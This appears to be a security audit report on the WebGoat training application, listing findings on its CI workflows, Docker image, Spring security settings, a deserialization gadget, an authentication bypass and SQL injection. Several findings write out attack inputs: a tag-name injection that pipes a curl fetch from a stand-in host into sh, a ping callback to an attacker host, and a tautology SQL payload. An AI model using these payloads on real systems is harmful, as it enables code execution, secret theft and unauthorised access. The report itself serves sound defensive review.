
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs (CI supply-chain)
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-494
- **Evidence**:
```
-   name: Checkout git repository
    uses: actions/checkout@v7
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
...
-   uses: actions/checkout@v7
```
- **Explanation**: All external actions are referenced by branch-style/major tags (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than full-length commit SHAs. Tags are mutable: if any of these repositories (especially third-party ones like `pre-commit/action` or `pre-commit-ci/lite-action`, which are outside GitHub's first-party trust boundary) is compromised or a tag is force-moved, arbitrary attacker-controlled code executes in this workflow on every push to `main` and on every pull request. That grants the injected code access to the job's `GITHUB_TOKEN` and the runner environment, enabling tampering with the repository or poisoning build artifacts. GitHub's own security hardening guidance requires pinning third-party actions to a full commit SHA for exactly this reason.

### [LOW] Workflow grants default (unrestricted) GITHUB_TOKEN permissions — no least-privilege `permissions:` block
- **File**: `.github/workflows/build.yml:1`
- **CWE**: CWE-272
- **Evidence**:
```
name: "Main / Pull requests build"
on:
    pull_request:
        ...
jobs:
    pre-commit:
        ...
```
- **Explanation**: The workflow defines no top-level or job-level `permissions:` block, so both jobs run with the repository's default GITHUB_TOKEN permissions. If the repo has not restricted the default token to read-only (the GitHub default for older repositories is per-read/write contents), any compromised dependency or action executed in these jobs (see the unpinned-action finding above) can use the token to push commits, modify releases, or alter workflow files. A pull_request-triggered job running untrusted contributor code combined with a broadly scoped token amplifies the impact. Declaring `permissions: contents: read` (or `{}` at top level with per-job grants) confines the blast radius of a CI compromise.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in `run` steps (script injection)
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```yaml
      - name: "Set labels for ${{ github.ref }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
      - name: Build with Maven
        run: |
          mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow triggers on any pushed tag matching `v*`, and the tag name (`github.ref_name`) is interpolated directly into a `bash -e` script under `${{ }}` expansion. Git tag names may contain shell metacharacters (`$`, `(`, `)`, `"`, `` ` ``, `;`, `|`), so anyone able to create a tag on `WebGoat/WebGoat` (by default every collaborator with write access, without any code review — tag names are never reviewed) can push e.g. `v1$(curl -s https://evil.sh/payload|sh)`. The payload executes on the runner with the job's privileges: a `GITHUB_TOKEN` with `contents: write` (can push commits, tamper with releases/workflows) and access to `secrets.DOCKERHUB_TOKEN`, which is then used to `docker login` and push to `webgoat/webgoat`. Exfiltrating that token lets an attacker publish backdoored `webgoat/webgoat:latest` images — a supply-chain attack on a widely used security tool. Note the tainted value also flows through `GITHUB_ENV` into a second sink at line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`) and into the Docker image tags at lines 68/81, so sanitizing only one line is insufficient; use an intermediate env var (`env: REF_NAME: ${{ github.ref_name }}` quoted in shell) instead of direct interpolation.

### [MEDIUM] Third-party and first-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```yaml
      - name: "Create release"
        uses: softprops/action-gh-release@v3
...
      - name: Push the changes to new branch
        uses: devops-infra/action-commit-push@v1.5.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
...
      - name: Create PR
        uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: All actions in this workflow (`softprops/action-gh-release@v3` at line 37, `docker/setup-qemu-action@v4.2.0`, `docker/setup-buildx-action@v4`, `docker/login-action@v4.7.0`, `docker/build-push-action@v7.3.0`, `actions/checkout@v7`, and the third-party `devops-infra/action-commit-push@v1.5.0` / `devops-infra/action-pull-request@v1.4.0`) are referenced by mutable tags. Tags can be silently re-pointed by the action maintainer or an attacker who compromises the upstream account, so a poisoned action version executes inside this workflow at release time. Because this workflow grants `contents: write` and `pull-requests: write` and handles `secrets.DOCKERHUB_TOKEN`, a single compromised action tag yields arbitrary code execution on the runner, secret exfiltration, the ability to push malicious commits/PRs to the repo, and publication of backdoored Docker images to `webgoat/webgoat` — with no diff visible in this repository. Pin every action to a full-length commit SHA (e.g. `uses: softprops/action-gh-release@<40-char-sha>`), especially the non-GitHub-owned `devops-infra/*` actions that receive the `GITHUB_TOKEN`.

## Dockerfile

### [LOW] Base image referenced by mutable tag without digest pinning
- **File**: `Dockerfile:2`
- **CWE**: CWE-494
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is pulled by a mutable tag (`25-jdk-noble`) instead of an immutable digest (`@sha256:...`). Anyone able to influence the registry path or the upstream tag contents (registry compromise, tag reuse upstream, image-pulling proxy tampering) can silently swap the JDK layers for a backdoored image, and every rebuild will trust it because no integrity check pins the exact artifact. This is a supply-chain integrity weakness: a malicious image would run as the container's process (the WebGoat application and its exposed ports 8080/9090). Pin the image by digest and verify it in CI to close this gap.

## pom.xml



## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### HIGH: Insecure deserialization gadget executing OS commands in `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-77` (sink at line 67)
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: This `Serializable` class performs a dangerous side effect — `Runtime.getRuntime().exec(taskAction)` — directly inside `readObject()`, turning it into a deserialization gadget. Any application feature that deserializes attacker-influenced data (an endpoint accepting serialized Java objects, a cookie/session/token carrying a serialized blob, a message queue, etc.) lets an attacker achieve command execution on the server: they craft a serialized `VulnerableTaskHolder` with `taskAction` set to a command and `requestedExecutionTime` set to the current time. The "outdated" check (lines 54-60) is not a security control — the attacker fully controls `requestedExecutionTime` and simply stamps it with `LocalDateTime.now()` at payload-creation time, so the payload remains valid for 10 minutes. The prefix/length guard (`sleep`/`ping`, < 22 chars) is trivially satisfied (e.g., `ping evil.example.com`, `sleep 20`) and only limits, but does not prevent, execution: the attacker can run commands on the server, use `ping` for internal network probing/exfiltration callbacks, or use `sleep` for resource-exhaustion DoS. Command output is even logged back (lines 68-72), aiding the attacker. The class should never execute logic in `readObject`; deserialization of untrusted data must be avoided entirely (e.g., use a safe format like JSON and, if Java serialization is unavoidable, enforce allow-list filters such as `ObjectInputFilter` that exclude gadget classes).

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: All state-changing requests (POST/PUT/DELETE) are authenticated solely via the `JSESSIONID` cookie, and CSRF protection is turned off application-wide. An attacker can host a page that silently submits cross-origin requests (form POST, `fetch` with credentials in some setups) using a victim's active session, invoking any authenticated endpoint on their behalf — e.g., changing user data, triggering lesson/service endpoints, or performing actions as an admin if the victim holds `WEBGOAT_ADMIN`. Since security headers are also disabled (line 72), there are no compensating browser-side mitigations configured by the application.

### [HIGH] Passwords stored and verified without hashing (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-98`
- **CWE**: CWE-261
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs plaintext comparison, so every user password is persisted in the user store in cleartext. Any read access to the backing store (SQL injection elsewhere, database backup, log/debug exposure of the `UserService` data) immediately yields all credentials, including privileged accounts, enabling mass account takeover. The class is deprecated by Spring Security precisely because of this; a `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` should be used instead.

### [HIGH] Spring Boot Actuator endpoints exposed unauthenticated
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is permitted without authentication. Unauthenticated attackers can query endpoints such as `/actuator/env`, `/actuator/configprops`, `/actuator/mappings`, `/actuator/threaddump`, and `/actuator/heapdump`, which disclose internal configuration, environment variables (often containing database credentials, API keys, secrets) and heap dumps containing session identifiers and user data. If management endpoints like `/actuator/restart`, `/actuator/shutdown`, or env-based property refresh are enabled, this exposure can escalate to denial of service or remote code execution.

### [MEDIUM] All security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's headers removes `X-Frame-Options`/`frame-ancestors` (the application can be framed and its authenticated users clickjacked), `X-Content-Type-Options` (browsers may MIME-sniff responses into script execution), HSTS, and cache-control directives on authenticated responses (sensitive pages may be cached by intermediaries or the browser). This is a wholesale removal of browser-side protection mechanisms rather than a targeted configuration, and it compounds the disabled CSRF protection.

### [LOW] Unauthenticated write access to mail delivery endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306
- **Evidence**:
```
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: `POST /mail` requires no session or authentication while reading mail (`GET /mail`) stays authenticated. Any unauthenticated party who can reach the application can deliver arbitrary messages into users' mailboxes, enabling in-app phishing/social-engineering content shown to logged-in users. Impact is bounded by what the `/mail` endpoint does with the payload, but the write path is a fully open, unauthenticated entry point into per-user state.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java



## src/main/java/org/owasp/webgoat/container/users/UserService.java



## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass — security-question checks skipped when expected parameters are absent
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63`
- **CWE**: CWE-287
- **Evidence**:
```
    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
```
- **Explanation**: Each answer check is guarded by `containsKey`, so the verification only fails when the parameter is present *and* wrong. The only unconditional gate is the entry-count check at line 59, which requires exactly two entries but does not constrain their names. An attacker therefore submits any two arbitrary parameters (e.g., `foo=a&bar=b`): the size check passes, both `containsKey` guards short-circuit to false, and `verifyAccount` returns `true` with zero knowledge of the security answers. Additionally, the `userId` argument is never used, so verification is never bound to the account being recovered — the method validates against a fixed store regardless of which account is targeted. This completely bypasses the account-verification (account recovery) step, enabling account takeover.

### [LOW] Hard-coded plaintext security answers in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:18`
- **CWE**: CWE-798
- **Evidence**:
```
    static {
      userSecQuestions.put("secQuestion0", "Dr. Watson");
      userSecQuestions.put("secQuestion1", "Baker Street");
    }
```
- **Explanation**: The verification credentials (security-question answers) are hard-coded directly in the source and stored in plaintext, rather than loaded from a data store in salted/hashed form. Anyone who obtains the source (repository access, decompiled artifact, public code) learns the valid answers and can pass verification for the account `1223445` without any attack against the verification logic. Even as simulated data, credential material shipped in code is a concrete secret-management weakness.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation in prepared statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The query is assembled by concatenating the attacker-controlled request parameters `username_login` and `password_login` *before* the statement is prepared, so the use of `PreparedStatement` provides no protection — the input is interpreted as SQL, not bound as a parameter. The username is restricted to the literal `"Larry"` (line 39), but `password_login` is only checked for non-emptiness. An attacker submits `password_login` = `' OR '1'='1`, producing:

  `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`

  Due to operator precedence this evaluates as `(userid='Larry' AND password='') OR ('1'='1')`, which is always true, so `resultSet.next()` succeeds and the endpoint returns the secret (`flags.getFlag(5)`) to an unauthenticated attacker — a complete authentication bypass on this endpoint and disclosure of the challenge flag. Depending on the underlying database, injected SQL could also be extended (e.g., `UNION SELECT` or boolean-blind techniques) to read arbitrary data from other tables accessible to the application's DB user. The fix is to parameterize the query with `?` placeholders and bind `username_login`/`password_login` via `setString()`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java



## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java



## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java



## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java



## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java



## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java



## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java



## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java



## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java



## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java



## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java



## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java



## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java



## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java



## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java



## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java



## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java



## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java



## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java



## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java



## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java



## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java



## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java



## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java



## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java



## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java



## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java



## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java



## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java



## src/main/java/org/owasp/webgoat/webwolf/FileServer.java



## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java



## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java



## src/main/resources/application-webgoat.properties



## src/main/resources/lessons/jwt/js/jwt-refresh.js



## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js


